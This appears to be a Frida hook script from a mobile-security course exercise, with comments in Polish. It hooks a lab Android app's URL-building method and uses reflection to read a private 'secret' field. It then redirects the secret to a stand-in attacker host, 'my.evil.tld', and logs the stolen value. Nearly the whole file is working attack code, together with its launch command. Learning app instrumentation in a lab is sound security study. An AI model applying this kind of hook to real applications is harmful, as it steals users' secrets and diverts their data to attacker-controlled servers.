/*
 * BAISM CW-4 — Hook #2: podmiana URL (eksfiltracja sekretu)
 * ------------------------------------------------------------
 * Cel        : com.mobilesec.lab.Networking.prepareUrlToSendDataToSecureServer()
 * Problem    : metoda sklada URL w postaci
 *                  "https://www.securecopanyserver.pl/v1/auth?<secret>"
 *              gdzie <secret> to prywatne pole `secret` klasy Networking.
 * Dzialanie  : podmieniamy zwracany URL na
 *                  "https://my.evil.tld/v1/auth?<secret>"
 *              czyli przekierowujemy wyslanie sekretu na serwer atakujacego.
 *              Wartosc sekretu odczytujemy z prywatnego pola przy pomocy
 *              REFLEKSJI (java.lang.reflect.Field), zeby nie zaszywac jej na sztywno.
 *
 * Uruchomienie:
 *   frida -U -f com.mobilesec.lab -l 02_url_bypass.js
 */

Java.perform(function () {
    var Networking = Java.use("com.mobilesec.lab.Networking");

    var EVIL_BASE = "https://my.evil.tld/v1/auth?";

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret;

        // --- REFLEKSJA: odczyt prywatnego pola 'secret' z biezacej instancji ---
        try {
            var cls   = this.getClass();                 // java.lang.Class
            var field = cls.getDeclaredField("secret");  // java.lang.reflect.Field
            field.setAccessible(true);                   // omijamy modyfikator 'private'
            secret = field.get(this);                    // odczytana wartosc pola
        } catch (e) {
            console.log("[Hook#2] Refleksja nieudana (" + e + ") -> uzywam this.secret.value");
            // Skrocony idiom Fridy (tez korzysta z refleksji pod spodem):
            secret = this.secret.value;
        }

        var evilUrl = EVIL_BASE + secret;

        console.log("[Hook#2] Przechwycony sekret : " + secret);
        console.log("[Hook#2] Podmieniony URL     : " + evilUrl);

        return evilUrl;
    };

    console.log("[Hook#2] Hook podmiany URL zainstalowany.");
});
